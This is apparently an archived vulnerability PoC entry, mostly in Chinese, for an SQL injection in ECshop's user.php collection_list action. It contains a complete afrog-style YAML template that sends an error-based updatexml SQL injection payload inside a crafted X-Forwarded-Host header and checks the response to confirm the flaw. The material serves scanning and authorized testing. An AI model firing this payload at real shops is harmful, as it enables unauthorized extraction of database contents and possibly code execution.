---
title: 'ecshop-collection-list-sqli: ECshop Collection List sqli'
cve: ''
severity: 高危
type: ''
vendor: shopex
product: ECshop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecshop-collection-list-sqli.yaml
biupoc_url: https://poc.biu.life/ti/pIP2htG46CH2OT5atPwqT9C5gPqOGqkoQ8SyDaoRqRDw_LbBF_pipfmotmJpUl9vbxltMuMi6NO_tSt2NZ7fbmswAA
references:
- https://github.com/zhibx/fscan-Intranet/blob/main/yml/ecshop-collection-list-sqli.yml
- https://cve.imfht.com/poc_detail/96727c5260fe857a6f0000ed1dd4a2a442482f50
- https://www.ddosi.org/f-vuln/
- https://github.com/chaitin/xray/issues/1493
- https://www.exploit-db.com/exploits/33960
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-410-sql-injection_23779
- https://github.com/ShopeX/ECShop/issues/4
- https://cve.imfht.com/product/EcShop?lang=en
---

# ecshop-collection-list-sqli: ECshop Collection List sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pIP2htG46CH2OT5atPwqT9C5gPqOGqkoQ8SyDaoRqRDw_LbBF_pipfmotmJpUl9vbxltMuMi6NO_tSt2NZ7fbmswAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ECshop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ECshop Collection List 存在 SQL 注入漏洞，攻击者可通过该漏洞获取数据库敏感信息，甚至执行任意代码。

## PoC

```yaml
id: ecshop-collection-list-sqli

info:
  name: ECshop Collection List sqli
  author: 曦shen
  severity: high
  description: |-
    ECshop Collection List 存在 SQL 注入漏洞，攻击者可通过该漏洞获取数据库敏感信息，甚至执行任意代码。
  tags: ecshop,sqli
  created: 2023/10/25

set:
  r1: randomInt(10000, 99999)
rules:
  r0:
    request:
      method: GET
      path: /user.php?act=collection_list
      headers:
        X-Forwarded-Host: 45ea207d7a2b68c49582d2d22adf953apay_log|s:55:"1' and updatexml(1,insert(md5({{r1}}),1,1,0x7e),1) and '";|45ea207d7a2b68c49582d2d22adf953a
    expression: response.body.bcontains(bytes(substr(md5(string(r1)), 1, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_ecshop-collection-list-sqli-ecshop-collection-list-sqli.yaml`](../../pocs/2025/2025_ecshop-collection-list-sqli-ecshop-collection-list-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecshop-collection-list-sqli.yaml
- https://github.com/zhibx/fscan-Intranet/blob/main/yml/ecshop-collection-list-sqli.yml
- https://cve.imfht.com/poc_detail/96727c5260fe857a6f0000ed1dd4a2a442482f50
- https://www.ddosi.org/f-vuln/
- https://github.com/chaitin/xray/issues/1493
- https://www.exploit-db.com/exploits/33960
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-410-sql-injection_23779
- https://github.com/ShopeX/ECShop/issues/4
- https://cve.imfht.com/product/EcShop?lang=en
